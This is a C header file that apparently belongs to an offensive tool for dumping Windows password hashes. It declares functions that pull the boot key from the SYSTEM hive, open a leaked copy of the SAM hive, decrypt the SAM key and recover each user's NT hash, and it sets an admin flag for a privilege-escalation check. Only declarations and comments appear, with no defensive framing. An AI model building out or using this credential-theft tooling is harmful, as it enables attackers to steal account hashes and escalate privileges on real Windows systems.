#pragma once
#include "common.h"

// Maximum users we'll enumerate from SAM
#define MAX_SAM_USERS 64

// Decrypted user credential entry
typedef struct _SAM_USER_ENTRY {
    DWORD  dwRid;
    WCHAR  wszUsername[256];
    BYTE   bNTHash[16];        // Decrypted NT hash
    BOOL   bHashValid;         // TRUE if hash was successfully decrypted
    BOOL   bIsAdmin;           // Set later during escalation check
} SAM_USER_ENTRY, *PSAM_USER_ENTRY;

// Result of SAM dump operation
typedef struct _SAM_DUMP_RESULT {
    SAM_USER_ENTRY  Users[MAX_SAM_USERS];
    DWORD           dwUserCount;
    BYTE            bBootKey[16];
} SAM_DUMP_RESULT, *PSAM_DUMP_RESULT;

// Extract the boot key from the live SYSTEM hive.
// Reads JD/Skew1/GBG/Data class names and applies the permutation table.
BOOL ExtractBootKey(BYTE bBootKey[16]);

// Open a SAM hive file (from the leaked copy) using offreg,
// extract the boot key from SYSTEM, and decrypt all user NT hashes.
// wszSAMPath — path to the leaked SAM file
// pResult    — output structure filled with decrypted user entries
BOOL DumpSAMHashes(const WCHAR* wszSAMPath, PSAM_DUMP_RESULT pResult);

// Decrypt the SAM account F value to get the SAM encryption key.
// bBootKey   — 16-byte boot key
// pbF        — raw F value from SAM\Domains\Account
// cbF        — size of F value
// bSamKey    — output 16-byte SAM key
BOOL DecryptSAMKey(const BYTE bBootKey[16], const BYTE* pbF, DWORD cbF, BYTE bSamKey[16]);

// Decrypt a single user's NT hash.
// bSamKey    — 16-byte SAM encryption key
// dwRid      — user RID
// pbV        — raw V value from user's key
// cbV        — size of V value
// bNTHash    — output 16-byte NT hash
BOOL DecryptNTHash(const BYTE bSamKey[16], DWORD dwRid, const BYTE* pbV, DWORD cbV, BYTE bNTHash[16]);
